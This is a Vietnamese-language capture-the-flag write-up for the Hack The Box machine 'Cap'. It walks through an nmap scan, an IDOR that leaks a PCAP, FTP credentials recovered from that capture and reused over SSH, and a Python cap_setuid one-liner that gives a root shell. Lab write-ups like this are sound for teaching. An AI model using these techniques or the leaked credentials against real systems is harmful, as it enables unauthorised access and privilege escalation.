# Link máy: https://app.hackthebox.com/machines/Cap



# Attack Vector


- Nathan: Nmap ->  Web Enumeratin -> File Disclosure via IDOR -> Pcap Analyst -> Credentilas as Nathan -> SSH -> Nathan user
- root: System Enumeration -> Python 3.8 setuid capabilities -> set uid 0 -> root 





# Nmap


```bash
┌─[gerryhtb@parrot]─[~/Desktop/lab]
└──_ $nmap -sC -sV 10.129.85.62
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-30 18:12 +07
Stats: 0:00:55 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE Timing: About 99.77% done; ETC: 18:13 (0:00:00 remaining)
Nmap scan report for 10.129.85.62
Host is up (0.092s latency).
Not shown: 997 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 fa:80:a9:b2:ca:3b:88:69:a4:28:9e:39:0d:27:d5:75 (RSA)
|   256 96:d8:f8:e3:e8:f7:71:36:c5:49:d5:9d:b6:a4:c9:0c (ECDSA)
|_  256 3f:d0:ff:91:eb:3b:f6:e1:9f:2e:8d:de:b3:de:b2:18 (ED25519)
80/tcp open  http    Gunicorn
|_http-server-header: gunicorn
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

```

- Nhận xét vè Host:
  - cổng 21 chạy FTP: không mở anonymous login
  - cổng 22 chạy SSH: cho biest máy Linux và là my ubuntu
  - cổng 80 chạy HTTP Gunicorn server




# Web Enumeration


Trang web:

![alt text](image.png)

###   IDOR – Insecure Direct Object Reference

Trong quá trình enumerate web application, attacker phát hiện endpoint /data/id cho phép truy xuất dữ liệu dựa trên giá trị ID được cung cấp.

Ứng dụng không thực hiện kiểm tra quyền truy cập phù hợp đối với đối tượng được yêu cầu, dẫn đến khả năng truy cập dữ liệu của các đối tượng khác bằng cách thay đổi ID.

Đáng chú ý, ID 0 trả về một file PCAP chứa dữ liệu mạng. File này trở thành nguồn thông tin quan trọng cho bước khai thác tiếp theo.



![alt text](image-1.png)



# Shell as nathan


Dựa trên file PCAP có được, các packet về FTP protocol không được mã hóa làm lộ ra credentials quan trọng: nathan:Buck3tH4TF0RM3!

![alt text](image-2.png)




Từ đó, attacker tiến hành credentials reuse trên ssh để tóm được shell của nathan.

![alt text](image-3.png)



# shell as root


Attacker thực hiện System Enumeration bằng file linpeas.sh, phát hiện ra được capabilities của python3.8 giúp setuid của user về 0. Đây là misconfiguration capabilities giúp user leo quyền lên root

Proof:
```bash
nathan@cap:~$ getcap -r / 2>/dev/null
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
/usr/bin/ping = cap_net_raw+ep
/usr/bin/traceroute6.iputils = cap_net_raw+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep
```



POC:


```bash
nathan@cap:~$ /usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
root@cap:~# id
uid=0(root) gid=1001(nathan) groups=1001(nathan)
root@cap:~#
```

